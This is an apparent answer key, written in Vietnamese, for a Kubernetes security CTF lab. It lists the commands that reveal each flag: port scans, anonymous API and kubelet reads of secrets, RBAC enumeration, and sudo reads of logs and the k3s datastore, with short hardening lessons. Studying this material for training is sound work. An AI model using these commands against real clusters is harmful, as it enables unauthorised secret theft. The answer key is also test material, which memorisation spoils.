# Lời giải CTF

Lệnh cho ra flag; sau đó `bash /lab/ctf.sh submit <ID> '<flag>'`. Tất cả đã được chạy thử và nộp đúng.

## Không xác thực

**U1 — HTTP header.** Quét NodePort rồi xem header.

```bash
nmap -Pn -sT --open -p 30000-30500 172.30.50.11 | grep open
curl -sI http://172.30.50.11:30090/ | grep -i x-build-token || echo "(chạy ctf.sh setup trước)"
```

**U2 — chứng chỉ TLS.** Thông tin tổ chức (`O=`) trong chứng chỉ.

```bash
openssl s_client -connect 172.30.50.21:30443 </dev/null 2>/dev/null | openssl x509 -noout -subject || echo "(chạy ctf.sh setup trước)"
```

Bài học: chứng chỉ công khai với mọi người kết nối; đừng nhét thông tin nội bộ vào đó.

**U3 — API ẩn danh.** Secret được trả về dạng base64.

```bash
curl -sk https://172.30.50.11:6443/api/v1/namespaces/ops/secrets | jq -r '.items[] | select(.metadata.name=="backup-credentials").data.note // empty' | base64 -d; echo
```

**U4 — cổng read-only.** `/pods` chứa nguyên biến môi trường.

```bash
curl -s http://172.30.50.11:10255/pods http://172.30.50.12:10255/pods | grep -oE 'FLAG\{U4_[0-9a-f]+\}' | head -1 || true
```

**Q5.** `curl -sk https://172.30.50.11:6443/version | jq -r .gitVersion`

## Xác thực API (quyền thấp)

```bash
A="--kubeconfig /reports/ctf/auditor-default.yaml"
kubectl $A get ns shop -o jsonpath='{.metadata.annotations.owner-note}'; echo      # A1
kubectl $A get clusterrolebindings -o json | jq -r '.items[] | select(.subjects[]?.namespace=="shop") | "\(.metadata.name) -> \(.roleRef.name)"'
kubectl $A get clusterrole report-reader -o jsonpath='{.rules}' 2>/dev/null; echo
kubectl $A get clusterrolebinding report-reader -o jsonpath='{.metadata.annotations.change-ticket}' 2>/dev/null; echo   # A2
```

## Xác thực host

```bash
nssh weak-agent 'sudo cat /var/backups/ops-handover.txt' || true                               # H1
nssh default-server 'sudo journalctl -t backup-job --no-pager' | grep -oE 'FLAG\{H2_[0-9a-f]+\}' | tail -1       # H2
nssh hardened-server 'sudo cat /var/lib/rancher/k3s/server/logs/audit.log' | jq -r 'select(.objectRef.name=="debug-notes" and .verb=="delete") | .userAgent' 2>/dev/null | tail -1   # H3
nssh default-server "sudo sh -c \"grep -a -o 'FLAG{H4_[0-9a-f]*}' /var/lib/rancher/k3s/server/db/state.db*\"" | sort -u || true   # H4
```

- H1: tìm file ai cũng đọc được: `find /var -xdev -type f -perm -004 -newer /etc/lab-release`.
- H2: log là nơi bí mật hay bị lộ.
- H3: audit log cho biết ai xoá, từ đâu, bằng gì (`userAgent` tự khai nên giả được).
- H4: không mã hoá at-rest thì ai đọc được file database là đọc được Secret, bỏ qua RBAC.
- Đã chạy `setup` nhiều lần thì journal và datastore còn flag cũ: chọn flag khớp 2 ký tự đầu/cuối hiện trong `ctf list`.

## Đọc kết quả công cụ

| ID | Lệnh |
|---|---|
| Q1 | `bash /lab/audit-kube-bench.sh weak-server` → cột FAIL |
| Q2 | `bash /lab/audit-kube-bench.sh default-agent` → cột "CÁC MỤC FAIL" |
| Q3 | `nssh default-server 'sudo kube-bench run --config-dir /opt/lab/profiles/common/kube-bench --benchmark mycorp-1.0 --targets node' \| grep FAIL` |
| Q4 | `python3 /lab/read-nessus.py /nessus/sample/SAMPLE-synthetic.nessus --count Critical` |
